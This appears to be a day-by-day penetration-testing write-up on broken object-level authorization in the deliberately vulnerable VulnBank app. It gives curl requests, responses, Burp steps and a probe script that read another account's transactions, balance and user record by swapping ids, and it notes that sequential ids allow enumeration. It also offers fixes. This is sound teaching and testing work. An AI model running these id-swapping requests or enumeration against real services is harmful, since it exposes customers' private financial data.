# Day 05 — Broken Object Level Authorization (BOLA / IDOR)

**Target:** `https://vulnbank.org` (hosted Commando-X/vuln-bank)
**Date:** 2026-12-12
**Class:** Broken Object Level Authorization — OWASP **API1:2023**, CWE-639 / CWE-284
**Tracker items:** #8 (BOLA — transaction history), #9 (BOLA — user object)

---

## Summary

Several endpoints identify the target object with an id taken straight from the
request — an account number in the query string or URL, or a user id in the
path — and then return that object **without checking it belongs to the caller**.
Any logged-in user can therefore read any other user's balance, transaction
history and profile by changing one number.

I proved this using **two accounts I registered myself**: an "attacker"
(`sj_test_5ae23c`, account `1962747082`) and a "victim" (`sj_victim_aaa30b`,
account `3649544468`, user id `11367`). Every cross-account request below was
made with the attacker's own token against the victim account I own — I did not
touch any real user's data.

---

## Why this matters (plain terms)

Logging in proves **who you are**. It does not, on its own, prove you're allowed
to see a **specific record**. A correct server checks both: "is this a valid
user?" *and* "does this account/record belong to them?" VulnBank does the first
and skips the second. So the token for my $0 test account is enough to read the
finances of account number `3649544468`, or `0000000001`, or any other — the
server never asks whether that account is mine.

---

## Setup

Register a second account to act as the victim (so testing stays on accounts I
own):

```bash
curl -s -X POST https://vulnbank.org/register \
  -H 'Content-Type: application/json' \
  -d '{"username":"sj_victim_aaa30b","password":"<redacted>"}'
# -> account_number 3649544468, user_id 11367, balance 1000.0
```

Log in as the **attacker** to get its legitimate token:

```bash
curl -s -X POST https://vulnbank.org/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"sj_test_5ae23c","password":"<redacted>"}'
# -> token eyJ0eXAiOiJKV1Q...  (user_id 10942, account 1962747082)
```

---

## Finding A — Transaction history of any account (item #8)

`GET /api/transactions?account_number=<n>` returns the transactions for whatever
account number you put in `n`. To show real data leaking, I first had the victim
(whose account I own) send a $50 transfer, then read it back **with the attacker
token**:

```bash
curl -s -H "Authorization: Bearer <ATTACKER_TOKEN>" \
  "https://vulnbank.org/api/transactions?account_number=3649544468"
```
```json
{
  "account_number": "3649544468",
  "transactions": [
    {
      "amount": 50.0,
      "description": "day05 seed",
      "from_account": "3649544468",
      "id": 18749,
      "timestamp": "2026-12-12 12:20:36.920687",
      "to_account": "1962747082",
      "transaction_type": "transfer"
    }
  ]
}
```

The attacker's token belongs to account `1962747082`, yet the server returned
account `3649544468`'s ledger — counterparties, amounts, descriptions and
timestamps. An attacker learns who a victim pays and how much.

## Finding B — Balance of any account

`GET /check_balance/<account_number>` leaks the balance **and the username** of
any account:

```bash
curl -s -H "Authorization: Bearer <ATTACKER_TOKEN>" \
  "https://vulnbank.org/check_balance/3649544468"
```
```json
{ "account_number": "3649544468", "balance": 950.0,
  "status": "success", "username": "sj_victim_aaa30b" }
```

## Finding C — Full user object + `is_admin` (item #9)

`GET /api/v3/user/<id>` returns the whole user record for any user id, including
the `is_admin` flag — which also hands an attacker a way to find admin accounts:

```bash
curl -s -H "Authorization: Bearer <ATTACKER_TOKEN>" \
  "https://vulnbank.org/api/v3/user/11367"
```
```json
{ "status": "success",
  "user": { "account_number": "3649544468", "balance": 950.0,
            "bio": null, "id": 11367, "is_admin": false,
            "username": "sj_victim_aaa30b" } }
```

---

## Scale: the ids are sequential

My two accounts came back as user ids `10942` and `11367` — small, consecutive
integers. Account numbers are 10 digits but are also handed out in order. So the
object space is **enumerable**: a script could walk user ids `1, 2, 3, …` and
pull every account's balance and profile, including which accounts are admins.
Day 1 already showed `/debug/users` holds ~9,680 users, so the blast radius is
the entire customer base.

**I did not enumerate real users.** The missing-authorization check is fully
proven with the two accounts I own; walking real ids would expose third parties
and isn't necessary to demonstrate the bug. On a local instance this is where
you'd run the full sweep.

---

## Reproduce with the script

[`scripts/bola_probe.py`](scripts/bola_probe.py) runs the baseline + the three
cross-account reads and labels each verdict:

```bash
python3 scripts/bola_probe.py --base https://vulnbank.org \
  --token <ATTACKER_TOKEN> \
  --mine-account 1962747082 \
  --victim-account 3649544468 --victim-id 11367
```

```
[baseline / own account] GET /api/transactions?account_number=1962747082
    status : HTTP 200
[victim transactions] GET /api/transactions?account_number=3649544468
    status : HTTP 200
    verdict: BOLA CONFIRMED (read another user's object)
[victim balance] GET /check_balance/3649544468
    status : HTTP 200
    verdict: BOLA CONFIRMED (read another user's object)
[victim user object] GET /api/v3/user/11367
    status : HTTP 200
    verdict: BOLA CONFIRMED (read another user's object)
```

---

## Reproduce in Burp Suite

1. **Log in as yourself** through Burp's browser so your token is in use.
2. **Capture a self-read.** Find a request that returns *your own* data — e.g.
   `GET /api/transactions?account_number=<yours>`, `GET /check_balance/<yours>`,
   or `GET /api/v3/user/<your-id>` — and *Send to Repeater*.
3. **Swap the object id.** Change the `account_number` (or the `/user/<id>`) to a
   **second account you own**, leaving *your* `Authorization: Bearer` token
   untouched. *Send*.
4. You get the other account's transactions / balance / user object back → BOLA:
   the server never checks the object belongs to the caller.

> ROE: point it only at a second account you registered. Incrementing the id
> across real users' records is the destructive version — not done on the shared
> host.

## Impact & severity

| | |
|---|---|
| **Confidentiality** | High — any user's balance, transaction history and profile |
| **Integrity** | None via these endpoints (reads only; transfers are bound to the caller's token) |
| **Availability** | None |
| **Privilege needed** | Low — any registered user ($0 account) |

**CVSS 3.1:** `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` → **6.5 (Medium)**

The score is per-request confidentiality; the *aggregate* exposure (every
customer's finances, enumerable) is what makes this serious in practice.

---

## Fix

- On every object lookup, check ownership server-side: derive the account/user
  from the **authenticated token**, not from a client-supplied id. E.g.
  `WHERE account_number = :acct AND owner_id = :token_user_id`.
- Don't return `is_admin` (or any field the client doesn't need) in user
  responses — least data, not most.
- Use unguessable identifiers (UUIDs) so ids can't be walked, as defence in
  depth — but ownership checks are the real fix, not obscurity.

---

## Notes / ROE

- All cross-account access was between two accounts I registered. No real user
  data was read or exfiltrated.
- Virtual-card and bill-payment BOLA (tracker #9's card/bill half) are deferred
  to Day 13/14, where those features are set up and tested in full.
